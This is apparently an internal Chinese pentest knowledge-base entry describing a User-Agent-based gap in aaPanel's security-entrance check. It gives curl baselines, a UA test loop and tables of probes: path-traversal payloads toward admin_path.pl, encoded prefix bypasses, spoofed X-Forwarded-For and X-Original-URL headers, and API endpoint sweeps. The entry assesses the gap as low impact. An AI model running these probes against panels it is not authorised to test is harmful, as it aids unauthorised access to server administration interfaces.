# aaPanel 安全入口（entrance）UA 维度覆盖缺口

> 适用：aaPanel / 宝塔**国际版**，nginx 前置 + 「安全入口 security entrance」入口层 + Flask/Werkzeug 应用层。
> 与 kb#29525（方法 × 参数键 × 路径形态三维）的区别：本条把 **User-Agent 抽成独立维度**；29525 里所有「302/199 即判定穿透」的结论都必须以「测试时用的是浏览器 UA」为前提复核，否则 UA 分叉会被误读成参数键绕过。
> 与 kb#29543（IP 头 / 别名 / 版本阴性判据）互补：那条讲哪些头无效，本条讲**必须带哪个头**才不产生假阴性。

## 1. 一句话

同一条 URL `/login?dologin=True`：
- 默认 `curl/8.x` UA → **404 / 138B**（入口层兜底，与随机路径逐字节同 md5）
- 完整浏览器 UA（含 `Mozilla/5.0 (Windows NT 10.0; Win64; x64)`）→ **302 / 199B**（Werkzeug 应用层 Redirecting 模板，`Location: /login`）

⇒ 判读入口层是否被绕过，**UA 必须作为受控变量**；只测一种 UA 会得出与事实相反的结论。

## 2. 前置条件

- 目标 aaPanel 已启用安全入口：根路径与随机串返回同一个 404（记下状态码 + 字节数 + md5 三要素）
- **必须直连源站**：`curl -k --noproxy '*' --path-as-is`
  - `-k`：面板证书常与 IP 不匹配（HTTP 端口不需要）
  - `--noproxy '*'`：走本机/平台 mitm 代理对高位端口常见 TLS EOF，会把阳性判成阴性
  - `--path-as-is`：后面做前缀/编码绕过矩阵时必须，否则 curl 自己会归一化路径
- 零 Cookie / 零 Authorization / 零口令；串行 ≥1.5s，不要并发

## 3. 第一步：三态基线（判读前提，缺一发都会误判）

```bash
B='https://<panel_ip>:<port>'
# ① 入口层兜底：根路径与随机串必须 状态码 + 字节数 + md5 三者全同
curl -sk --noproxy '*' --path-as-is -D h0 -o b0 "$B/"
curl -sk --noproxy '*' --path-as-is -o b0r "$B/zq9x7k2m4p"
md5sum b0 b0r
# 期望 404 / 138B / md5 7389d931c86b3d7bb6b8af46d8c4172b，且响应头带 x-frame-options: SAMEORIGIN

# ② nginx 静态层未命中（≠ 入口层兜底！）
curl -sk --noproxy '*' --path-as-is -o b1 -w '%{http_code} %{size_download}\n' \
  "$B/static/....//data/admin_path.pl"
# 期望 404 / 146B / md5 8eec510e…，【无】x-frame-options

# ③ nginx 非法 URI
curl -sk --noproxy '*' --path-as-is -o b2 -w '%{http_code} %{size_download}\n' \
  "$B/static/%2e%2e%2f%2e%2e%2fdata%2fadmin_path.pl"
# 期望 400 / 150B / md5 7f077f1f…
```

**为什么必须先做**：三种 404 的 md5 各不相同（138B 入口层 / 146B 静态层 / 400 非法 URI）。后面任何一条响应，只有与 **138B 那一条**同 md5 才能叫「被入口层拦住」；拿 146B 当基线会把「静态层没这个文件」误判成「入口层覆盖到位」。

## 4. 第二步：主判据 —— UA 交替 5 轮

```bash
B='https://<panel_ip>:<port>'
UA_BROWSER='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

for i in 1 2 3 4 5; do
  curl -sk --noproxy '*' --path-as-is -o c$i -w "curl    %{http_code} %{size_download}\n" \
    "$B/login?dologin=True"
  md5sum c$i
  curl -sk --noproxy '*' --path-as-is -A "$UA_BROWSER" -D h$i -o w$i \
    -w "browser %{http_code} %{size_download}\n" "$B/login?dologin=True"
  md5sum w$i
  sleep 1.6
done
head -c 250 w1        # 看正文是不是 Werkzeug 模板
grep -iE '^(location|content-type|x-frame-options):' h1
```

### 判据（三条同时成立才算数）

1. **分叉稳定**：默认 UA 5/5 = `404 / 138B`（md5 = 基线 7389d931…）；浏览器 UA 5/5 = `302 / 199B`（md5 前 6 位 280c34…）
2. **302 正文是 Werkzeug 模板**，逐字特征：
   `<!doctype html><html lang=en><title>Redirecting...</title><h1>Redirecting...</h1><p>You should be redirected automatically to the target URL: <a href="/login">/login</a>`
3. 响应头 `location: /login`、`content-type: text/html; charset=utf-8`

**为什么能排除 nginx 层 rewrite**：nginx 原生重定向模板是 `<html><head><title>302 Found</title>...<hr><center>nginx</center>`。正文是 `Redirecting...` ⇒ 请求真的进了 Python 应用层。

## 5. 第三步：UA 子串定位（决定"带哪一段"）

| UA | 结果 |
|---|---|
| `Mozilla/5.0 (Windows NT 10.0; Win64; x64)`（仅这一段） | **302 / 199** |
| 完整 Chrome/131 桌面 UA | **302 / 199** |
| Linux Chrome UA（同样含上面那段） | **302 / 199** |
| `Mozilla/5.0` | 404 / 138 |
| `AppleWebKit/537.36` | 404 / 138 |
| `Chrome/131` | 404 / 138 |
| `Safari/537.36` | 404 / 138 |
| `python-requests/2.31` / `Wget/1.21` / 随机串 | 404 / 138 |

⇒ 判定依赖 UA 里是否存在 **`Mozilla/5.0 (Windows NT 10.0; Win64; x64)` 这一整段**，不是"像浏览器就行"。换版本号（131→130）不影响，缺平台段则命中不了。

## 6. 危害边界（本实例实测止步点，别夸大）

| 请求（浏览器 UA） | 结果 |
|---|---|
| 跟随 302 → `GET /login`（HTTP/2 与 --http1.1 各一次） | final `404 / 138B`，与基线同 md5 ⇒ **自指死循环**，拿不到登录页/口令验证面 |
| `GET /v2`（无尾斜杠） | `308 / 249B`，`Location: http://<host>/v2/`，正文 Werkzeug；`Set-Cookie: <32hex>=<uuid>.<sig>; Secure; HttpOnly; SameSite=Lax` |
| 回放该 Cookie → `GET /v2/` | `404 / 138B` 同基线 ⇒ 只有匿名会话可签发，无任何有效身份 |
| 20 条业务 API：`/ajax?action=get_version│GetSystemTotal│getPanelHomeInfo│GetSoftList│GetTaskCount`、`/config?action=get_settings2│get_config`、`/site?action=get_sites`、`/files?action=GetDir`、`/database?action=GetDatabasesList`、`/plugin?action=get_soft_list`、`/system?action=GetSystemTotal`、`/crontab?action=GetCrontab`、`/ssl?action=GetSSL`、`/firewall?action=GetFirewallStatus`、`/panel?action=get_panel_ssl_status`、`/public?action=get_public_config`、`/v2/panel/public/get_public_config`、`/v2/virtual/get_server_address.json` | **20/20 `404 / 138B`** 同基线 ⇒ 穿透面不扩展到业务 API，无数据/执行面 |
| 前缀绕过：`/login/../ajax?action=GetSystemTotal`、`/login/%2e%2e/ajax?action=...`、`/login/..%2fajax?action=...` | 全 `404 / 138B` |
| 头部绕过：`X-Original-URL` / `X-Rewrite-URL` / `X-Forwarded-Prefix` | 无效果 |
| IP 头：`X-Real-Ip: 127.0.0.1` / `X-Forwarded-For: 127.0.0.1`（对 `/`、`/login`、`/login?dologin=True`） | 全 `404 / 138B` |
| `/apsess_<32hex>` / `/apsess_<32hex>/login` / `/apsess_<32hex>/ajax?...` | 全 `404 / 138B`（服务端不放行 apsess 前缀） |
| 静态目录：`/static/js/`、`/static/css/` | `200 / 0B`；`/static/vite/`、`/static/vite/js/`、`/static/ace/` → `403 / 548B` ⇒ autoindex 关闭，不可枚举 |

静态件可匿名取（app.js 214287B、public.js 236679B、index.js 2184B / js 126488B），但全量 grep **无** api_key/secret/口令、**无**内网 IP、**无**面板语义版本（只有 Vite 构建号 `version=1791538283700`），因此无法对齐 CVE 区间。

**结论**：危害上限 = "入口防护在 UA 维度存在覆盖缺口 + Flask 应用层真实可达 + 匿名会话可签发"，**未取得登录页、未取得凭据验证面、未取得有效身份**。定级 low。

## 7. 失败原因速查

| 现象 | 原因 / 处理 |
|---|---|
| 全部 `000` / TLS handshake 失败 / EOF | 走了代理；`--noproxy '*'` + `-k` 直连 |
| 浏览器 UA 也是 404/138 同基线 | 该实例/版本的 entrance 不看 UA；或 UA 段不完整（缺 `(Windows NT 10.0; Win64; x64)`） |
| 只测默认 curl UA 就判"入口覆盖完整" | **最常见的假阴性**，必须两组 UA 交替 |
| 302 但正文是 `302 Found` + `nginx` | 前置层 rewrite，不是应用层，结论不成立 |
| 加了 `-L` 看到最终 404 就以为阴性 | 必须**不跟随**重定向，看原始 302 + 响应体 |
| 历史"参数键 dologin 穿透"复现不出来 | 先看当时用的 UA；UA 分叉会伪装成参数键绕过 |
| 把 146B 的 nginx 静态 404 当入口层基线 | 三态基线必须分清（138B 带 x-frame-options / 146B 不带 / 400 150B） |

## 8. 证伪条件

以下任一条成立即本条不成立：

1. 默认 `curl/8.x` UA 对 `GET /login?dologin=True` 也返回 `302 / 199B`；
2. 浏览器 UA 与默认 UA 的响应一致（状态码 / 字节数 / md5 三者同）；
3. 302 响应正文是非 Werkzeug 家族模板（如 nginx 原生 302 页）。

## 9. 延伸用法

把 UA 作为第一维度、其余维度做矩阵：`UA ∈ {默认 curl, 仅平台段, 完整 Chrome, 空 UA, 随机}` × `路径 ∈ {/, /login, /login?dologin, /ajax?action=..., 随机串}` × `方法 ∈ {GET, HEAD, POST}`。每个格子 1 发、间隔 ≥1.5s。凡响应与 **138B 基线** 不同（状态码/字节数/md5 任一不同）即为入口层未覆盖点；命中后再按 §6 逐条确认落点是否可用，**不要把"状态码不同"直接当成危害成立**。